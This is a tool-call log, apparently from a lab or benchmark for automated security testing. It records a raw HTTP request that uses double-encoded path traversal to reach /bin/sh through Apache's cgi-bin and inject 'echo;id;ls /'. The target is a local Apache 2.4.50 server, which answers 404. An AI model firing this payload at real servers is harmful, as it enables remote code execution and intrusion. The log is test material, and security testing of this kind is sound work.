# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-2-2
- **Identifier**: cgi_double_encoding_post_rce
- **Call ID**: 3IfQJTaO5G4KBoaRF86SkJVipxi

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: "no"
keyword: www-data
method: GET
packet: |-
    POST /cgi-bin/.%252e/%252e%252e/%252e%252e/%252e%252e/bin/sh HTTP/1.1
    Host: 127.0.0.1:32796
    User-Agent: Mozilla/5.0
    Content-Type: application/x-www-form-urlencoded

    echo;id;ls /
redirect-times: 3
show-request: "yes"
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: Packet (raw HTTP request)
[info] packet target: [POST] http://127.0.0.1:32796/cgi-bin/.%252e/%252e%252e/%252e%252e/%252e%252e/bin/sh (https=false)
[info] request packet (202 bytes):
POST /cgi-bin/.%252e/%252e%252e/%252e%252e/%252e%252e/bin/sh HTTP/1.1
Host: 127.0.0.1:32796
User-Agent: Mozilla/5.0
Content-Type: application/x-www-form-urlencoded
Content-Length: 12

echo;id;ls /
[info] remote 127.0.0.1:32796 is open
[info] dns: 601ns, connect: 804.606µs, server: 747.251µs, total: 2.101907ms
[info] response: HTTP/1.1 404 Not Found (body size: 196)
[info] request packet [size:202] saved to /home/djx/yakit-projects/temp/http-request-825824183.txt
[info] response packet [size:355] saved to /home/djx/yakit-projects/temp/http-response-181738945.txt
[info] response packet (355 bytes):
HTTP/1.1 404 Not Found
Date: Thu, 03 Dec 2026 05:11:10 GMT
Server: Apache/2.4.50 (Unix)
Content-Type: text/html; charset=iso-8859-1
Content-Length: 196

<!DOCTYPE HTML PUBLIC "-//IETF//DTD HTML 2.0//EN">
<html><head>
<title>404 Not Found</title>
</head><body>
<h1>Not Found</h1>
<p>The requested URL was not found on this server.</p>
</body></html>

[info] searching keyword pattern: www-data
``````````

## STDERR

(empty)
